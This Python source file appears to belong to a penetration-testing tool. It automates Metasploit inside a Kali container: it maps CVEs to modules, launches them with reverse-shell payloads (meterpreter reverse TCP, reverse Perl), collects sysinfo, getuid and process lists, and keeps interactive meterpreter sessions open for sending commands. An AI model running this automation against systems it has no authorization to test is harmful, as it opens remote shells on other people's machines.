"""
Metasploit client — exploitation layer.

Handles all Metasploit-related operations: module discovery, exploit execution,
interactive tmux sessions, and CVE→module indexing.
Execution is routed through docker exec on the Kali container.
"""

import asyncio
import re
from datetime import datetime
from typing import Any, Dict, List, Optional

from loguru import logger


class MetasploitClient:
    def __init__(self, container_name: str = "recoon-kali"):
        self.container_name = container_name

    # ------------------------------------------------------------------
    # Docker exec transport (local to this client)
    # ------------------------------------------------------------------

    async def _run_command_docker_exec(self, command: str, timeout: int = 300) -> str:
        logger.info(f"[DockerExec/MSF] $ {command}")
        try:
            proc = await asyncio.create_subprocess_exec(
                "docker", "exec", self.container_name, "bash", "-c", command,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.STDOUT,
            )
            lines: list[str] = []

            async def _stream() -> None:
                assert proc.stdout is not None
                async for raw in proc.stdout:
                    lines.append(raw.decode("utf-8", errors="replace").rstrip())

            try:
                await asyncio.wait_for(_stream(), timeout=float(timeout))
            except asyncio.TimeoutError:
                try:
                    proc.kill()
                except Exception:
                    pass
            await proc.wait()
            return "\n".join(lines)
        except Exception as e:
            logger.error(f"[DockerExec/MSF] failed: {e}")
            return ""

    # ------------------------------------------------------------------
    # Payload / LHOST helpers
    # ------------------------------------------------------------------

    @staticmethod
    def _pick_payload(module: str) -> Optional[str]:
        """Return an explicit payload override, or None to let Metasploit choose.

        The default configured payload (cmd/linux/http/x86/meterpreter_reverse_tcp)
        works reliably for most modules as long as LHOST is correct.
        Only override when a module's compatible-payload list is known to exclude
        the default — add cases here as needed.
        """
        # These module families default to cmd/unix/reverse_bash which uses /dev/tcp —
        # not available in all bash builds (e.g., Metasploitable2). Use reverse_perl instead.
        bash_defaulters = (
            "exploit/unix/misc/",
            "exploit/unix/irc/",
            "exploit/unix/webapp/",
        )
        if any(module.startswith(p) for p in bash_defaulters):
            return "cmd/unix/reverse_perl"
        return None

    async def _resolve_lhost(self, target_ip: str) -> str:
        """Return the Kali container IP that routes to target_ip.

        Uses 'ip route get <target>' so the kernel picks the right source
        address automatically — works for both Docker-network targets and
        external/LAN targets without any subnet hard-coding.
        Falls back to 0.0.0.0 if the command fails.
        """
        try:
            out = await self._run_command_docker_exec(
                f"ip route get {target_ip} | grep -oP 'src \\K\\S+'",
                timeout=5,
            )
            ip = out.strip().splitlines()[0].strip()
            if ip and re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ip):
                logger.info(f"[MSF] Resolved LHOST={ip} for target {target_ip}")
                return ip
        except Exception as e:
            logger.warning(f"[MSF] LHOST resolution failed: {e}")
        return "0.0.0.0"  # nosec B104 — fallback LHOST inside Kali container

    # ------------------------------------------------------------------
    # Module discovery
    # ------------------------------------------------------------------

    async def _find_msf_module(self, cve_id: str) -> Optional[str]:
        """Look up the best Metasploit module for a CVE using the pre-built index.
        Falls back to a direct grep if the index is not available.
        """
        try:
            from app.core.state import app_state
            if app_state.msf_module_index is not None:
                module = app_state.msf_module_index.get(cve_id)
                logger.info(f"[MSF] Index lookup {cve_id} → {module}")
                return module
        except Exception:
            pass

        logger.info(f"[MSF] Fallback grep for {cve_id}")
        num = cve_id.removeprefix("CVE-")
        try:
            out = await self._run_command_docker_exec(
                f"grep -rl \"'CVE', '{num}'\" /usr/share/metasploit-framework/modules/ 2>/dev/null",
                timeout=15,
            )
            return self._best_module_from_paths(out)
        except Exception as e:
            logger.warning(f"[MSF] grep fallback failed: {e}")
        return None

    async def build_msf_cve_index(self) -> Dict[str, Optional[str]]:
        """Build a complete CVE → best Metasploit module index in one grep pass."""
        logger.info("[MSF] Building CVE→module index (one-time grep)…")
        try:
            out = await self._run_command_docker_exec(
                "grep -ro \"'CVE', '[0-9][0-9]*-[0-9][0-9]*'\" "
                "/usr/share/metasploit-framework/modules/ --include=\"*.rb\" 2>/dev/null",
                timeout=60,
            )
        except Exception as e:
            logger.error(f"[MSF] Index build failed: {e}")
            return {}

        raw: Dict[str, list] = {}
        for line in out.splitlines():
            m = re.match(r"(.+\.rb):'CVE', '(\d{4}-\d+)'", line)
            if not m:
                continue
            filepath, cve_num = m.group(1), m.group(2)
            cve_id = f"CVE-{cve_num}"
            mod = self._filepath_to_module(filepath)
            if mod:
                raw.setdefault(cve_id, []).append(mod)

        index: Dict[str, Optional[str]] = {}
        for cve_id, modules in raw.items():
            for prefix in ("exploit/", "post/", "auxiliary/"):
                hit = next((m for m in modules if m.startswith(prefix)), None)
                if hit:
                    index[cve_id] = hit
                    break

        logger.info(f"[MSF] Index ready: {len(index)} CVEs mapped to modules")
        return index

    @staticmethod
    def _filepath_to_module(filepath: str) -> Optional[str]:
        """Convert an .rb file path to a Metasploit module name."""
        m = re.search(r"/modules/(exploits|auxiliary|post|encoders|nops|payloads)/(.+?)\.rb$", filepath)
        if not m:
            return None
        family, rest = m.group(1), m.group(2)
        family = "exploit" if family == "exploits" else family
        return f"{family}/{rest}"

    @staticmethod
    def _best_module_from_paths(grep_out: str) -> Optional[str]:
        """Pick the best module from a newline-separated list of .rb file paths."""
        modules = []
        for path in grep_out.splitlines():
            mod = MetasploitClient._filepath_to_module(path.strip())
            if mod:
                modules.append(mod)
        if not modules:
            return None
        for prefix in ("exploit/", "post/", "auxiliary/"):
            hit = next((m for m in modules if m.startswith(prefix)), None)
            if hit:
                return hit
        return modules[0]

    # ------------------------------------------------------------------
    # Exploitation
    # ------------------------------------------------------------------

    async def metasploit_exploit(
        self,
        cve_id: str,
        target_ip: str,
        target_port: int,
        module: Optional[str] = None,
    ) -> Dict[str, Any]:
        """Attempt to exploit a vulnerability using Metasploit via docker exec."""
        try:
            if not module:
                module = await self._find_msf_module(cve_id)

            if not module:
                return {
                    "status": "no_module",
                    "cve_id": cve_id,
                    "target": f"{target_ip}:{target_port}",
                    "output": (
                        f"No Metasploit module found for {cve_id}.\n"
                        f"Try: searchsploit {cve_id}"
                    ),
                }

            lhost = await self._resolve_lhost(target_ip)
            payload = self._pick_payload(module)
            logger.info(f"[MSF] Using module {module} against {target_ip}:{target_port} (LHOST={lhost}, payload={payload or 'default'})")
            payload_line = f"set PAYLOAD {payload}\n" if payload else ""
            rc = (
                f"use {module}\n"
                f"{payload_line}"
                f"set RHOSTS {target_ip}\n"
                f"set RPORT {target_port}\n"
                f"set LHOST {lhost}\n"
                f"run -j\n"
                f"sleep 3\n"
                f"sessions -C sysinfo -i 1\n"
                f"sessions -C getuid -i 1\n"
                f"sessions -C ps -i 1\n"
                f"sessions -K\n"
                f"exit\n"
            )
            rc_path = f"/tmp/recoon_msf_{cve_id.replace('-', '_')}.rc"  # nosec B108 — /tmp inside isolated Kali container
            cmd = f"cat > {rc_path} << 'RCEOF'\n{rc}RCEOF\nmsfconsole -n -q -r {rc_path}"
            output = await self._run_command_docker_exec(cmd, timeout=600)
            return {
                "status": "success",
                "cve_id": cve_id,
                "module": module,
                "target": f"{target_ip}:{target_port}",
                "output": output,
            }
        except Exception as e:
            logger.error(f"Metasploit exploit error: {e}")
            return {"status": "error", "error": str(e), "cve_id": cve_id,
                    "target": f"{target_ip}:{target_port}"}

    async def metasploit_start_interactive(
        self,
        cve_id: str,
        target_ip: str,
        target_port: int,
        module: Optional[str] = None,
    ) -> Dict[str, Any]:
        """Start msfconsole in a tmux session and drop into meterpreter.

        The tmux session keeps running after this method returns, allowing
        the user to send commands via metasploit_exec.
        """
        if not module:
            module = await self._find_msf_module(cve_id)
        if not module:
            return {
                "status": "no_module",
                "cve_id": cve_id,
                "target": f"{target_ip}:{target_port}",
                "output": f"No Metasploit module found for {cve_id}.\nTry: searchsploit {cve_id}",
                "session_name": None,
            }

        # DoS/scanner auxiliary modules never open sessions — fail immediately
        if re.match(r"auxiliary/(dos|scanner|gather)/", module):
            return {
                "status": "no_session",
                "cve_id": cve_id,
                "target": f"{target_ip}:{target_port}",
                "output": f"Module {module} is a {module.split('/')[1]} auxiliary — it does not open sessions.\nThis CVE may not be exploitable on this target.",
                "session_name": None,
            }

        lhost = await self._resolve_lhost(target_ip)
        payload = self._pick_payload(module)
        session_name = f"recoon_msf_{cve_id.replace('-', '_').replace('.', '_').lower()}"
        rc_path = f"/tmp/recoon_msf_interactive_{cve_id.replace('-', '_')}.rc"  # nosec B108 — /tmp inside isolated Kali container

        payload_line = f"set PAYLOAD {payload}\n" if payload else ""
        rc = (
            f"use {module}\n"
            f"{payload_line}"
            f"set RHOSTS {target_ip}\n"
            f"set RPORT {target_port}\n"
            f"set LHOST {lhost}\n"
            f"set ForceExploit true\n"
            f"run -j\n"
            f"sleep 5\n"
            f"sessions -i 1\n"
        )

        logger.info(f"[MSF-Interactive] Starting tmux session {session_name} for {cve_id}")

        rc_escaped = rc.replace("'", "'\\''")
        await self._run_command_docker_exec(
            f"printf '%s' '{rc_escaped}' > {rc_path}",
            timeout=10,
        )

        await self._run_command_docker_exec(
            f"tmux kill-session -t {session_name} 2>/dev/null; true",
            timeout=5,
        )

        await self._run_command_docker_exec(
            f"tmux new-session -d -s {session_name} 'msfconsole -n -q -r {rc_path}'",
            timeout=10,
        )

        output = ""
        success = False
        session_type = "shell"
        for i in range(180):
            await asyncio.sleep(0.5)
            output = await self._run_command_docker_exec(
                f"tmux capture-pane -t {session_name} -p -S -100 2>/dev/null",
                timeout=5,
            )
            if "meterpreter >" in output:
                success = True
                session_type = "meterpreter"
                break
            if "Starting interaction with" in output or (
                "session" in output.lower() and "opened" in output.lower()
                and ("# " in output or "$ " in output)
            ):
                success = True
                session_type = "shell"
                break
            # "Exploit completed, but no session" is run -j noise — ignore it.
            # Only bail on real abort-level failures that prevent a session from ever opening.
            if "Exploit aborted due to failure" in output and "sessions -i" not in output:
                return {
                    "status": "failed",
                    "cve_id": cve_id,
                    "target": f"{target_ip}:{target_port}",
                    "output": output,
                    "session_name": None,
                }
            if i % 20 == 0 and i > 0:
                logger.info(f"[MSF-Interactive] Still waiting... ({i//2}s) last output: {output[-200:] if output else '(empty)'}")

        if not success:
            return {
                "status": "timeout",
                "cve_id": cve_id,
                "target": f"{target_ip}:{target_port}",
                "output": output,
                "session_name": None,
            }

        try:
            from app.core.state import get_app_state
            state = get_app_state()
            state.active_msf_sessions[session_name] = {
                "cve_id": cve_id,
                "target_ip": target_ip,
                "target_port": target_port,
                "module": module,
                "created_at": datetime.now().isoformat(),
            }
        except Exception as e:
            logger.warning(f"[MSF-Interactive] Could not store session in AppState: {e}")

        logger.info(f"[MSF-Interactive] Session ready: {session_name} (type={session_type})")
        return {
            "status": "success",
            "cve_id": cve_id,
            "module": module,
            "target": f"{target_ip}:{target_port}",
            "output": output,
            "session_name": session_name,
            "session_type": session_type,
        }

    async def metasploit_exec(self, session_name: str, command: str) -> str:
        """Send a command to an active msfconsole tmux session and return output.

        Works for both meterpreter sessions (meterpreter >) and Unix shell
        sessions (# or $) opened by exploits like vsftpd_234_backdoor.
        """
        before = await self._run_command_docker_exec(
            f"tmux capture-pane -t {session_name} -p -S -500 2>/dev/null",
            timeout=5,
        )
        before_lines = len(before.splitlines())

        safe_cmd = command.replace("'", "'\\''")
        await self._run_command_docker_exec(
            f"tmux send-keys -t {session_name} '{safe_cmd}' Enter",
            timeout=5,
        )

        after = before
        prompt_re = re.compile(r"(meterpreter\s*>|[$#]\s*$)", re.MULTILINE)
        for _ in range(30):
            await asyncio.sleep(0.5)
            after = await self._run_command_docker_exec(
                f"tmux capture-pane -t {session_name} -p -S -500 2>/dev/null",
                timeout=5,
            )
            tail = "\n".join(after.splitlines()[-5:])
            if prompt_re.search(tail):
                break

        new_lines = after.splitlines()[before_lines:]
        while new_lines and re.match(r"\s*(meterpreter\s*>?|[$#])\s*$", new_lines[-1]):
            new_lines.pop()

        return "\n".join(new_lines).strip() or "(no output)"

    async def searchsploit(self, query: str) -> Dict[str, Any]:
        """Search ExploitDB using searchsploit via NyxStrike."""
        from app.services.nyxstrike_client import nyxstrike_client
        try:
            result = await nyxstrike_client.execute_tool(
                "searchsploit_search", {"query": query}, timeout=60
            )
            return {"status": "success", "query": query, "output": result.get("output", "")}
        except Exception as e:
            logger.error(f"Searchsploit error: {e}")
            return {"status": "error", "error": str(e), "query": query}


# ------------------------------------------------------------------
# Module-level wrappers (public API used by background.py / scan.py)
# ------------------------------------------------------------------

async def run_metasploit_exploit(
    cve_id: str,
    target_ip: str,
    target_port: int,
    module: Optional[str] = None,
    container_name: str = "recoon-kali",
) -> Dict[str, Any]:
    return await MetasploitClient(container_name).metasploit_exploit(cve_id, target_ip, target_port, module)


async def run_metasploit_interactive(
    cve_id: str,
    target_ip: str,
    target_port: int,
    module: Optional[str] = None,
    container_name: str = "recoon-kali",
) -> Dict[str, Any]:
    return await MetasploitClient(container_name).metasploit_start_interactive(cve_id, target_ip, target_port, module)


async def run_msf_exec(
    session_name: str,
    command: str,
    container_name: str = "recoon-kali",
) -> str:
    return await MetasploitClient(container_name).metasploit_exec(session_name, command)


async def find_msf_module(cve_id: str, container_name: str = "recoon-kali") -> Optional[str]:
    return await MetasploitClient(container_name)._find_msf_module(cve_id)


async def build_msf_index(container_name: str = "recoon-kali") -> Dict[str, Optional[str]]:
    return await MetasploitClient(container_name).build_msf_cve_index()


async def run_searchsploit(query: str, container_name: str = "recoon-kali") -> Dict[str, Any]:
    return await MetasploitClient(container_name).searchsploit(query)
